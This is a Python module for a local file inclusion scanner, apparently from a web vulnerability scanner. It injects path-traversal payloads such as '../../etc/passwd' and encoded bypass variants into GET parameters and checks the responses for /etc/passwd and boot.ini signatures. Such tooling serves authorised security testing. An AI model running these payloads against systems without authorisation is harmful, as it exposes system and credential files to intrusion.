import os

PAYLOADS_FILE = os.path.join(os.path.dirname(__file__), "../payloads/lfi.txt")

LFI_SIGNATURES = [
    "root:x:0:0",
    "[boot loader]",
    "daemon:x:",
    "bin:x:",
    "# /etc/fstab",
]


class LFIScanner:
    def __init__(self, http_client, logger):
        self.client = http_client
        self.logger = logger
        self.vulnerabilities = []
        self.payloads = self._load_payloads()

    def _load_payloads(self):
        try:
            with open(PAYLOADS_FILE) as f:
                return f.read().splitlines()
        except FileNotFoundError:
            self.logger.warning("lfi.txt not found, using defaults")
            return [
                "../../etc/passwd",
                "../../../etc/passwd",
                "../../../../etc/passwd",
                "../../../../../../etc/passwd",
                "....//....//etc/passwd",
                "%2e%2e%2fetc%2fpasswd",
            ]

    def _is_vulnerable(self, response):
        if not response:
            return False
        return any(sig in response.text for sig in LFI_SIGNATURES)

    def _scan_url_params(self, url, params):
        for param in params:
            for payload in self.payloads:
                test_params = params.copy()
                test_params[param] = payload
                response = self.client.get(url, params=test_params)

                if self._is_vulnerable(response):
                    self.logger.vuln(f"LFI found! URL: {url} | Param: {param} | Payload: {payload}")
                    self.vulnerabilities.append({
                        "type": "Local File Inclusion (LFI)",
                        "url": url,
                        "method": "GET",
                        "payload": payload,
                        "parameter": param
                    })
                    break

    def scan(self, url, forms, params):
        self.logger.info(f"Running LFI scan on {url}")
        # LFI is mostly GET param based
        if params:
            self._scan_url_params(url, params)

    def get_results(self):
        return self.vulnerabilities
